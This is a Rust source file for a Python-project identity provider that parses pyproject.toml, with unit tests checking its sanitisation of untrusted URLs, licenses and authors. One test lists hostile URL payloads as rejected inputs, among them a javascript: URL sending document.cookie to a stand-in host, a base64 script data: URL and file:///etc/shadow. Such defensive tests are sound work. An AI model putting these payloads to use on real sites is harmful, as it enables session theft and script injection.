//! Python stack `project_identity` + `project_units` providers.

// `unwrap_used` only: tests unwrap tempdir / serde results throughout.
#![cfg_attr(test, allow(clippy::unwrap_used))]

mod units;

use std::path::Path;

use ops_about::identity::{ParsedManifest, provide_identity_from_manifest};
use ops_about::text_util::{contains_control_chars, has_allowed_url_scheme, trim_nonempty};
use ops_core::project_identity::{AboutFieldDef, base_about_fields, insert_homepage_field};
use ops_extension::{Context, DataProvider, DataProviderError, ExtensionType};
use serde::Deserialize;

const NAME: &str = "about-python";
const DESCRIPTION: &str = "Python project identity";
const SHORTNAME: &str = "about-python";
const DATA_PROVIDER_NAME: &str = "project_identity";

/// Python about extension over `pyproject.toml`.
#[non_exhaustive]
pub struct AboutPythonExtension;

ops_extension::impl_extension! {
    AboutPythonExtension,
    name: NAME,
    description: DESCRIPTION,
    shortname: SHORTNAME,
    types: ExtensionType::DATASOURCE,
    stack: Some(ops_core::stack::Stack::Python),
    data_provider_name: Some(DATA_PROVIDER_NAME),
    register_data_providers: |_self, registry| {
        let _ = registry.register(DATA_PROVIDER_NAME, Box::new(PythonIdentityProvider));
        let _ = registry.register(units::PROVIDER_NAME, Box::new(units::PythonUnitsProvider));
    },
    factory: PYTHON_ABOUT_FACTORY = |_, _| {
        Some((NAME, Box::new(AboutPythonExtension)))
    },
}

struct PythonIdentityProvider;

impl DataProvider for PythonIdentityProvider {
    fn name(&self) -> &'static str {
        DATA_PROVIDER_NAME
    }

    fn about_fields(&self) -> Vec<AboutFieldDef> {
        let mut fields = base_about_fields();
        insert_homepage_field(&mut fields);
        fields
    }

    fn provide(&self, ctx: &mut Context) -> Result<serde_json::Value, DataProviderError> {
        provide_identity_from_manifest(ctx.working_directory(), |root| {
            let Pyproject {
                name,
                version,
                description,
                license,
                requires_python,
                authors,
                homepage,
                repository,
                has_tool_uv,
            } = parse_pyproject(root).unwrap_or_default();

            // `symlink_metadata` so a hostile `uv.lock` symlink is not followed.
            let uses_uv = std::fs::symlink_metadata(root.join("uv.lock")).is_ok() || has_tool_uv;
            let stack_detail = build_stack_detail(requires_python.as_deref(), uses_uv);

            // Same resolved member set as the units provider, so card and table cannot drift;
            // a single-package project keeps `None` ("1" would say nothing).
            let workspace_members = units::read_workspace_members(root);
            let module_count = (!workspace_members.is_empty()).then_some(workspace_members.len());

            ParsedManifest::build(|m| {
                m.name = name;
                m.version = version;
                m.description = description;
                m.license = license;
                m.authors = authors;
                m.homepage = homepage;
                m.repository = repository;
                m.stack_label = "Python";
                m.stack_detail = stack_detail;
                m.module_label = "packages";
                m.module_count = module_count;
            })
        })
    }
}

fn build_stack_detail(requires_python: Option<&str>, uses_uv: bool) -> Option<String> {
    match (requires_python, uses_uv) {
        (Some(v), true) => Some(format!("Python {v} · uv")),
        (Some(v), false) => Some(format!("Python {v}")),
        (None, true) => Some("uv".to_string()),
        (None, false) => None,
    }
}

#[derive(Debug, Default)]
struct Pyproject {
    name: Option<String>,
    version: Option<String>,
    description: Option<String>,
    license: Option<String>,
    requires_python: Option<String>,
    authors: Vec<String>,
    homepage: Option<String>,
    repository: Option<String>,
    has_tool_uv: bool,
}

/// `[project]` is projected key by key via [`project_field`] so one mistyped key
/// (e.g. Poetry-style `authors`) cannot collapse the whole identity.
#[derive(Debug, Deserialize)]
struct RawPyproject {
    project: Option<toml::Table>,
    tool: Option<RawTool>,
}

/// Deserialise one `[project]` key; a type mismatch warns and degrades that key alone.
fn project_field<T>(project: &toml::Table, key: &str, manifest_path: &Path) -> Option<T>
where
    T: for<'de> Deserialize<'de>,
{
    let value = project.get(key)?;
    match T::deserialize(value.clone()) {
        Ok(parsed) => Some(parsed),
        Err(e) => {
            // Debug-format: the checkout path may carry newlines / ANSI that forge log records.
            tracing::warn!(
                path = ?manifest_path.display(),
                field = %format!("project.{key}"),
                error = %e,
                recovery = "skip-field",
                "failed to project a pyproject [project] field; other fields are unaffected"
            );
            None
        }
    }
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum LicenseField {
    Text(String),
    Table { text: Option<String>, file: Option<String> },
}

#[derive(Debug, Deserialize)]
struct RawAuthor {
    name: Option<String>,
    email: Option<String>,
}

/// One `[project].authors` entry: PEP 621 table, Poetry bare string, or skipped junk.
#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum RawAuthorEntry {
    Table(RawAuthor),
    Name(String),
    Unsupported(toml::Value),
}

/// One `[project.urls]` value; non-strings degrade per entry instead of failing the map.
#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum RawUrlEntry {
    Url(String),
    Unsupported(toml::Value),
}

#[derive(Debug, Deserialize)]
struct RawTool {
    // `IgnoredAny`: only presence matters, so the subtree is skipped, not materialised.
    uv: Option<serde::de::IgnoredAny>,
}

fn parse_pyproject(project_root: &Path) -> Option<Pyproject> {
    // Read once per root via the shared cache; the units provider parses the same text.
    let text = ops_about::manifest_cache::for_filename("pyproject.toml").read(project_root)?;
    let raw: RawPyproject = match toml::from_str(&text) {
        Ok(r) => r,
        Err(e) => {
            // Path included for multi-root attribution; Debug-formatted against log forging.
            tracing::warn!(
                path = ?project_root.join("pyproject.toml").display(),
                error = %e,
                recovery = "default-identity",
                "failed to project pyproject.toml into identity shape"
            );
            return None;
        }
    };

    let mut out = Pyproject {
        has_tool_uv: raw.tool.as_ref().and_then(|t| t.uv.as_ref()).is_some(),
        ..Pyproject::default()
    };
    if let Some(project) = raw.project {
        apply_project_table(&project, &project_root.join("pyproject.toml"), &mut out);
    }

    Some(out)
}

fn apply_project_table(project: &toml::Table, manifest_path: &Path, out: &mut Pyproject) {
    out.name = trim_nonempty(project_field::<String>(project, "name", manifest_path));
    out.version = trim_nonempty(project_field::<String>(project, "version", manifest_path));
    out.description = trim_nonempty(project_field::<String>(project, "description", manifest_path));
    out.requires_python =
        trim_nonempty(project_field::<String>(project, "requires-python", manifest_path));
    out.license = project_field::<LicenseField>(project, "license", manifest_path)
        .and_then(normalize_license);
    out.authors = format_authors(
        project_field::<Vec<RawAuthorEntry>>(project, "authors", manifest_path).unwrap_or_default(),
        manifest_path,
    );
    if let Some(urls) = project_field::<std::collections::BTreeMap<String, RawUrlEntry>>(
        project,
        "urls",
        manifest_path,
    ) {
        let urls = filter_url_entries(urls, manifest_path);
        let (homepage, repository) = extract_urls(&urls);
        out.homepage = homepage;
        out.repository = repository;
    }
}

/// PEP 621 license: string, `{ text }` or `{ file }`. A file is a path, not SPDX,
/// so it surfaces as `License file: <name>`; blank text is dropped.
fn normalize_license(license: LicenseField) -> Option<String> {
    match license {
        LicenseField::Text(s) => trim_nonempty(Some(s)),
        // Tried in value order: a whitespace-only `text` must not shadow the `file` arm
        // for `{ text = "  ", file = "LICENSE" }`.
        LicenseField::Table { text, file } => trim_nonempty(text)
            .or_else(|| trim_nonempty(file).map(|f| format!("License file: {f}"))),
    }
}

/// Blank author components are dropped rather than rendered as empty bullets.
fn format_authors(authors: Vec<RawAuthorEntry>, manifest_path: &Path) -> Vec<String> {
    authors
        .into_iter()
        .filter_map(|entry| match entry {
            RawAuthorEntry::Table(a) => {
                let name = trim_nonempty(a.name);
                let email = trim_nonempty(a.email);
                match (name, email) {
                    (Some(n), Some(e)) => Some(format!("{n} <{e}>")),
                    (Some(n), None) => Some(n),
                    // `<email>` matches the Node provider's `format_person` on the shared About card.
                    (None, Some(e)) => Some(format!("<{e}>")),
                    (None, None) => None,
                }
            }
            RawAuthorEntry::Name(s) => trim_nonempty(Some(s)),
            RawAuthorEntry::Unsupported(value) => {
                tracing::warn!(
                    path = ?manifest_path.display(),
                    field = "project.authors",
                    kind = value.type_str(),
                    recovery = "skip-author",
                    "unsupported [project].authors entry; keeping the remaining authors"
                );
                None
            }
        })
        .collect()
}

/// Skip (with a warn) non-string `[project.urls]` values so string siblings survive.
fn filter_url_entries(
    entries: std::collections::BTreeMap<String, RawUrlEntry>,
    manifest_path: &Path,
) -> std::collections::BTreeMap<String, String> {
    let mut out = std::collections::BTreeMap::new();
    for (key, entry) in entries {
        match entry {
            RawUrlEntry::Url(url) => {
                out.insert(key, url);
            }
            RawUrlEntry::Unsupported(value) => {
                // Key is verbatim manifest text: Debug-format against log forging.
                tracing::warn!(
                    path = ?manifest_path.display(),
                    field = "project.urls",
                    key = ?key,
                    kind = value.type_str(),
                    recovery = "skip-entry",
                    "unsupported [project.urls] value; keeping string-valued siblings"
                );
            }
        }
    }
    out
}

fn extract_urls(
    urls: &std::collections::BTreeMap<String, String>,
) -> (Option<String>, Option<String>) {
    let normalized = normalize_urls(urls);
    // `Documentation` is a distinct PEP 621 label, deliberately not a homepage fallback.
    let homepage = pick_url(&normalized, &["homepage", "home", "home-page"]);
    let repository = pick_url(
        &normalized,
        &["repository", "source", "source-code", "sourcecode", "code", "repo"],
    );
    (homepage, repository)
}

/// Index `[project.urls]` by normalised key (trimmed, lowercased, `-` as space).
/// On collision the first-seen entry wins and a warn names both raw keys and URLs.
fn normalize_urls(
    urls: &std::collections::BTreeMap<String, String>,
) -> std::collections::HashMap<String, (&String, &String)> {
    let mut out: std::collections::HashMap<String, (&String, &String)> =
        std::collections::HashMap::with_capacity(urls.len());
    for (k, v) in urls {
        let norm = normalize_url_key(k);
        if let Some((first_key, first_url)) = out.get(&norm) {
            // All fields are untrusted manifest text, so Debug-format them. `normalized_key` too:
            // normalisation only trims the ends, so an interior newline or ESC survives.
            tracing::warn!(
                normalized_key = ?norm,
                first_key = ?first_key,
                first_url = ?first_url,
                duplicate_key = ?k,
                duplicate_url = ?v,
                recovery = "keep-first",
                "pyproject [project.urls] keys collapse under normalisation; keeping first-seen entry"
            );
            continue;
        }
        out.insert(norm, (k, v));
    }
    out
}

fn pick_url(
    normalized: &std::collections::HashMap<String, (&String, &String)>,
    keys: &[&str],
) -> Option<String> {
    let raw = keys.iter().find_map(|target| {
        let target_norm = normalize_url_key(target);
        normalized.get(&target_norm).map(|(_, v)| (*v).clone())
    });
    // Untrusted input that becomes a clickable link: blank values, control bytes (stripping
    // would splice the tail into a working URL) and non-`http(s)` schemes are dropped,
    // never repaired.
    trim_nonempty(raw).filter(|s| !contains_control_chars(s)).filter(|s| has_allowed_url_scheme(s))
}

fn normalize_url_key(key: &str) -> String {
    key.trim().to_ascii_lowercase().replace('-', " ")
}

#[cfg(test)]
mod tests {
    use super::*;
    use ops_core::project_identity::ProjectIdentity;
    use ops_core::test_utils::capture_tracing;

    fn identity_from(pyproject: &str) -> ProjectIdentity {
        identity_from_with_files(pyproject, &[])
    }

    fn identity_from_with_files(pyproject: &str, extra: &[(&str, &str)]) -> ProjectIdentity {
        let dir = tempfile::tempdir().unwrap();
        ops_about::test_support::write_file(&dir.path().join("pyproject.toml"), pyproject);
        for (relative, content) in extra {
            ops_about::test_support::write_file(&dir.path().join(relative), content);
        }
        identity_at(dir.path())
    }

    fn identity_at(root: &Path) -> ProjectIdentity {
        let provider = PythonIdentityProvider;
        let mut ctx = ops_extension::Context::test_context(root.to_path_buf());
        serde_json::from_value(provider.provide(&mut ctx).unwrap()).unwrap()
    }

    #[test]
    fn pyproject_path_debug_escapes_control_characters() {
        let p = Path::new("a\nb\u{1b}[31mc/pyproject.toml");
        ops_about::test_support::assert_debug_escapes_control_chars(p.display());
    }

    #[test]
    fn build_stack_detail_python_with_uv() {
        assert_eq!(
            build_stack_detail(Some(">=3.11"), true),
            Some("Python >=3.11 · uv".to_string())
        );
    }

    #[test]
    fn build_stack_detail_python_only() {
        assert_eq!(build_stack_detail(Some(">=3.11"), false), Some("Python >=3.11".to_string()));
    }

    #[test]
    fn build_stack_detail_uv_only() {
        assert_eq!(build_stack_detail(None, true), Some("uv".to_string()));
    }

    #[test]
    fn build_stack_detail_neither() {
        assert_eq!(build_stack_detail(None, false), None);
    }

    #[test]
    fn about_fields_include_homepage() {
        let fields = PythonIdentityProvider.about_fields();
        assert!(fields.iter().any(|f| f.id == "homepage"));
    }

    #[test]
    fn whitespace_only_license_and_author_components_are_dropped() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"
license = "  "
authors = [{ name = "  ", email = "  " }]
"#,
        );

        assert!(id.license.is_none());
        assert!(id.authors.is_empty(), "expected empty: {:?}", id.authors);
    }

    #[test]
    fn whitespace_only_requires_python_does_not_render() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"
requires-python = "  "
"#,
        );

        assert_eq!(id.stack_detail, None);
    }

    #[test]
    fn pick_url_repository_takes_precedence_over_source_and_source_code() {
        const REPO_KEYS: &[&str] =
            &["repository", "source", "source-code", "sourcecode", "code", "repo"];

        let mut urls = std::collections::BTreeMap::new();
        urls.insert("Source-Code".to_string(), "https://example.com/sc".to_string());
        urls.insert("source".to_string(), "https://example.com/src".to_string());
        urls.insert("Repository".to_string(), "https://example.com/repo".to_string());

        let picked = pick_url(&normalize_urls(&urls), REPO_KEYS);
        assert_eq!(picked.as_deref(), Some("https://example.com/repo"));

        urls.remove("Repository");
        let picked = pick_url(&normalize_urls(&urls), REPO_KEYS);
        assert_eq!(picked.as_deref(), Some("https://example.com/src"));

        urls.remove("source");
        let picked = pick_url(&normalize_urls(&urls), REPO_KEYS);
        assert_eq!(picked.as_deref(), Some("https://example.com/sc"));
    }

    #[test]
    fn parse_minimal_pyproject() {
        let id = identity_from(
            r#"
[project]
name = "codeagent-bench"
version = "0.0.1"
description = "Benchmark harness for mix-and-match {coding-agent} x {MCP} x {prompts} evaluation"
readme = "README.md"
requires-python = ">=3.11"
license = { text = "MIT" }
authors = [{ name = "rsvaleri" }]
"#,
        );

        assert_eq!(id.name, "codeagent-bench");
        assert_eq!(id.version.as_deref(), Some("0.0.1"));
        assert_eq!(id.stack_label, "Python");
        assert_eq!(id.stack_detail.as_deref(), Some("Python >=3.11"));
        assert_eq!(id.license.as_deref(), Some("MIT"));
        assert_eq!(id.authors, vec!["rsvaleri"]);
        assert_eq!(id.module_label, "packages");
        assert_eq!(id.module_count, None);
    }

    #[test]
    fn uv_workspace_module_count_equals_the_units_provider_length() {
        let dir = tempfile::tempdir().unwrap();
        ops_about::test_support::write_file(
            &dir.path().join("pyproject.toml"),
            r#"
[project]
name = "root"
version = "0.0.0"

[tool.uv.workspace]
members = ["packages/*"]
"#,
        );
        ops_about::test_support::write_file(
            &dir.path().join("packages/alpha/pyproject.toml"),
            "[project]\nname = \"alpha\"\nversion = \"1.0.0\"\n",
        );
        ops_about::test_support::write_file(
            &dir.path().join("packages/beta/pyproject.toml"),
            "[project]\nname = \"beta\"\nversion = \"2.0.0\"\n",
        );
        std::fs::create_dir_all(dir.path().join("packages/not-a-pkg")).unwrap();

        let mut ctx = ops_extension::Context::test_context(dir.path().to_path_buf());
        let identity: ProjectIdentity =
            serde_json::from_value(PythonIdentityProvider.provide(&mut ctx).unwrap()).unwrap();
        let units: Vec<ops_core::project_identity::ProjectUnit> =
            serde_json::from_value(units::PythonUnitsProvider.provide(&mut ctx).unwrap()).unwrap();

        assert_eq!(units.len(), 2, "two members resolve, one does not");
        assert_eq!(
            identity.module_count,
            Some(units.len()),
            "the packages row must equal the units list length on the same fixture"
        );
    }

    #[test]
    fn detects_uv_from_lockfile() {
        let id = identity_from_with_files(
            r#"
[project]
name = "demo"
version = "0.1.0"
requires-python = ">=3.12"
"#,
            &[("uv.lock", "# uv lockfile\n")],
        );

        assert_eq!(id.stack_detail.as_deref(), Some("Python >=3.12 · uv"));
    }

    #[test]
    fn detects_uv_from_tool_table() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"

[tool.uv]
dev-dependencies = []
"#,
        );

        assert_eq!(id.stack_detail.as_deref(), Some("uv"));
    }

    #[test]
    fn license_file_form_is_labeled() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"
license = { file = "LICENSE" }
"#,
        );

        assert_eq!(id.license.as_deref(), Some("License file: LICENSE"));
    }

    #[test]
    fn blank_license_text_falls_through_to_the_file_form() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"
license = { text = "  ", file = "LICENSE" }
"#,
        );

        assert_eq!(id.license.as_deref(), Some("License file: LICENSE"));
    }

    #[test]
    fn blank_license_text_and_file_still_drops() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"
license = { text = "  ", file = "  " }
"#,
        );

        assert!(id.license.is_none(), "got: {:?}", id.license);
    }

    #[test]
    fn license_table_text_only_and_empty_table_are_unchanged() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"
license = { text = "MIT" }
"#,
        );
        assert_eq!(id.license.as_deref(), Some("MIT"));

        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"
license = {}
"#,
        );
        assert!(id.license.is_none(), "got: {:?}", id.license);
    }

    #[test]
    fn parses_urls_case_insensitive_and_kebab() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
homepage = "https://demo.dev"
source-code = "https://github.com/x/demo"
"#,
        );

        assert_eq!(id.homepage.as_deref(), Some("https://demo.dev"));
        assert_eq!(id.repository.as_deref(), Some("https://github.com/x/demo"));
    }

    #[test]
    fn parses_urls_homepage_and_repository() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "https://demo.dev"
Repository = "https://github.com/x/demo"
"#,
        );

        assert_eq!(id.homepage.as_deref(), Some("https://demo.dev"));
        assert_eq!(id.repository.as_deref(), Some("https://github.com/x/demo"));
    }

    #[test]
    fn mixed_value_urls_table_keeps_string_siblings_and_warns_per_entry() {
        let (id, warn_count) = ops_core::test_utils::count_warnings(|| {
            identity_from(
                r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "https://demo.dev"
Repository = "https://github.com/x/demo"
Funding = { url = "https://sponsor.dev" }
"#,
            )
        });

        assert_eq!(id.homepage.as_deref(), Some("https://demo.dev"));
        assert_eq!(id.repository.as_deref(), Some("https://github.com/x/demo"));
        assert_eq!(warn_count, 1);
    }

    #[test]
    fn whitespace_only_url_resolves_to_none() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "   "
"#,
        );

        assert!(
            id.homepage.is_none(),
            "whitespace-only Homepage must drop, got: {:?}",
            id.homepage
        );
    }

    #[test]
    fn homepage_with_embedded_newline_drops_field() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "https://demo.dev\nINJECTED"
"#,
        );

        assert!(
            id.homepage.is_none(),
            "Homepage with embedded LF must drop, got: {:?}",
            id.homepage
        );
    }

    #[test]
    fn repository_with_embedded_ansi_drops_field() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Repository = "https://demo.dev\u001b[31mfake"
"#,
        );

        assert!(
            id.repository.is_none(),
            "Repository with embedded ANSI escape must drop, got: {:?}",
            id.repository
        );
    }

    #[test]
    fn non_allowlisted_url_schemes_drop_the_homepage_and_repository() {
        for hostile in [
            "javascript:fetch('https://evil.tld/?c='+document.cookie)",
            "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
            "file:///etc/shadow",
            "vbscript:msgbox(1)",
        ] {
            let id = identity_from(&format!(
                r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "{hostile}"
Repository = "{hostile}"
"#
            ));

            assert!(
                id.homepage.is_none(),
                "Homepage must drop for {hostile:?}, got: {:?}",
                id.homepage
            );
            assert!(
                id.repository.is_none(),
                "Repository must drop for {hostile:?}, got: {:?}",
                id.repository
            );
        }
    }

    #[test]
    fn scheme_less_homepage_is_rejected() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Homepage = "example.com/x"
"#,
        );

        assert!(id.homepage.is_none(), "got: {:?}", id.homepage);
    }

    #[test]
    fn documentation_only_url_does_not_become_homepage() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Documentation = "https://docs.x"
"#,
        );

        assert!(
            id.homepage.is_none(),
            "Documentation must not be folded into homepage, got: {:?}",
            id.homepage
        );
    }

    #[test]
    fn colliding_url_keys_keep_the_first_seen_entry_and_warn() {
        let mut urls = std::collections::BTreeMap::new();
        // Both collapse to "home page"; "Home-Page" sorts first in BTreeMap order.
        urls.insert("Home-Page".to_string(), "https://first.dev".to_string());
        urls.insert("home page".to_string(), "https://second.dev".to_string());

        let (logs, picked) = capture_tracing(tracing::Level::WARN, || {
            pick_url(&normalize_urls(&urls), &["homepage", "home", "home-page"])
        });

        assert_eq!(picked.as_deref(), Some("https://first.dev"));
        assert!(
            logs.contains("first_key=\"Home-Page\""),
            "warn must name the first-seen raw key: {logs}"
        );
        assert!(
            logs.contains("duplicate_key=\"home page\""),
            "warn must name the colliding raw key: {logs}"
        );
        assert!(
            logs.contains("first_url=\"https://first.dev\""),
            "warn must carry the retained URL: {logs}"
        );
        assert!(
            logs.contains("duplicate_url=\"https://second.dev\""),
            "warn must carry the discarded URL: {logs}"
        );
        assert!(logs.contains("recovery=\"keep-first\""), "warn must state the recovery: {logs}");
    }

    #[test]
    fn colliding_url_keys_escape_control_chars_in_the_normalized_key() {
        let mut urls = std::collections::BTreeMap::new();
        // Both collapse to "home\n\u{1b}[31m page" under `normalize_url_key`.
        urls.insert("Home\n\u{1b}[31m-Page".to_string(), "https://first.dev".to_string());
        urls.insert("home\n\u{1b}[31m page".to_string(), "https://second.dev".to_string());

        let (logs, _) = capture_tracing(tracing::Level::WARN, || normalize_urls(&urls));

        assert!(logs.contains("normalized_key="), "the collision warn must fire: {logs}");
        assert!(
            logs.contains("normalized_key=\"home\\n\\u{1b}[31m page\""),
            "normalized_key must arrive Debug-escaped: {logs}"
        );
    }

    #[test]
    fn colliding_url_keys_in_a_manifest_keep_the_first_seen_homepage() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.0.0"

[project.urls]
Home-Page = "https://first.dev"
"home page" = "https://second.dev"
"#,
        );

        assert_eq!(id.homepage.as_deref(), Some("https://first.dev"));
    }

    #[test]
    fn fallback_to_dir_name_when_no_pyproject() {
        let dir = tempfile::tempdir().unwrap();
        let id = identity_at(dir.path());

        assert_eq!(id.stack_label, "Python");
        assert!(id.version.is_none());
        assert!(id.stack_detail.is_none());
    }

    #[test]
    fn invalid_pyproject_falls_back_to_directory_name_and_warns() {
        let dir = tempfile::tempdir().unwrap();
        let manifest = dir.path().join("pyproject.toml");
        ops_about::test_support::write_file(&manifest, "[project\nname = \"demo\"\n");

        let (logs, id) = capture_tracing(tracing::Level::WARN, || identity_at(dir.path()));

        assert!(!id.name.is_empty(), "the directory-name fallback must still yield a name");
        assert_ne!(id.name, "demo", "the broken manifest must not be trusted");
        assert!(id.version.is_none(), "got: {:?}", id.version);
        assert!(id.stack_detail.is_none(), "got: {:?}", id.stack_detail);
        assert!(
            logs.contains("recovery=\"default-identity\""),
            "warn must state the recovery: {logs}"
        );
        assert!(logs.contains("pyproject.toml"), "warn must name the manifest path: {logs}");
    }

    #[test]
    fn bare_string_authors_parse_and_keep_the_rest_of_the_project_table() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "1.2.3"
description = "A demo"
authors = ["Alice <a@x.com>", "Bob"]
"#,
        );

        assert_eq!(id.name, "demo");
        assert_eq!(id.version.as_deref(), Some("1.2.3"));
        assert_eq!(id.description.as_deref(), Some("A demo"));
        assert_eq!(id.authors, vec!["Alice <a@x.com>", "Bob"]);
    }

    #[test]
    fn one_malformed_project_field_degrades_only_that_field() {
        let dir = tempfile::tempdir().unwrap();
        ops_about::test_support::write_file(
            &dir.path().join("pyproject.toml"),
            r#"
[project]
name = "demo"
version = 3
description = "A demo"
requires-python = ">=3.11"
"#,
        );

        let (logs, id) = capture_tracing(tracing::Level::WARN, || identity_at(dir.path()));

        assert_eq!(id.name, "demo", "a sibling field must survive");
        assert_eq!(id.description.as_deref(), Some("A demo"));
        assert_eq!(id.stack_detail.as_deref(), Some("Python >=3.11"));
        assert!(id.version.is_none(), "got: {:?}", id.version);
        assert!(
            logs.contains("field=project.version"),
            "warn must name the offending field path: {logs}"
        );
        assert!(logs.contains("recovery=\"skip-field\""), "warn must state the recovery: {logs}");
    }

    #[test]
    fn unsupported_author_entry_is_skipped_not_fatal() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"
authors = [{ name = "Alice" }, 42]
"#,
        );

        assert_eq!(id.name, "demo");
        assert_eq!(id.authors, vec!["Alice"]);
    }

    #[test]
    fn email_only_author_renders_with_angle_brackets() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"
authors = [
    { email = "a@example.com" },
]
"#,
        );

        assert_eq!(id.authors, vec!["<a@example.com>".to_string()]);
    }

    #[test]
    fn author_with_name_and_email() {
        let id = identity_from(
            r#"
[project]
name = "demo"
version = "0.1.0"
authors = [
    { name = "Alice", email = "a@example.com" },
    { name = "Bob" },
]
"#,
        );

        assert_eq!(id.authors, vec!["Alice <a@example.com>", "Bob"]);
    }

    #[test]
    fn git_remote_fallback_when_no_repository_url() {
        let id = identity_from_with_files(
            r#"
[project]
name = "demo"
version = "0.1.0"
"#,
            &[(".git/config", "[remote \"origin\"]\n\turl = https://github.com/o/r.git\n")],
        );

        assert_eq!(id.repository.as_deref(), Some("https://github.com/o/r"));
    }

    #[test]
    fn extension_registers_identity_and_units_providers() {
        use ops_extension::{DataRegistry, Extension};

        let mut registry = DataRegistry::new();
        AboutPythonExtension.register_data_providers(&mut registry);
        assert_eq!(
            registry.provider_names(),
            vec!["project_identity", "project_units"],
            "both providers must land under distinct keys"
        );

        // Distinct payloads prove distinct providers: identity is an object, units an array.
        let dir = tempfile::tempdir().unwrap();
        ops_about::test_support::write_file(
            &dir.path().join("pyproject.toml"),
            r#"
[project]
name = "demo"
version = "0.1.0"

[tool.uv.workspace]
members = ["packages/alpha"]
"#,
        );
        ops_about::test_support::write_file(
            &dir.path().join("packages/alpha/pyproject.toml"),
            "[project]\nname = \"alpha\"\nversion = \"1.0.0\"\n",
        );
        let mut ctx = ops_extension::Context::test_context(dir.path().to_path_buf());
        let identity =
            registry.provide("project_identity", &mut ctx).expect("identity provider must answer");
        assert_eq!(identity["stack_label"], serde_json::json!("Python"));
        let units =
            registry.provide("project_units", &mut ctx).expect("units provider must answer");
        assert_eq!(
            units
                .as_array()
                .and_then(|a| a.first())
                .and_then(|u| u.get("name"))
                .and_then(serde_json::Value::as_str),
            Some("alpha"),
            "units payload must list the workspace member: {units}"
        );
    }
}
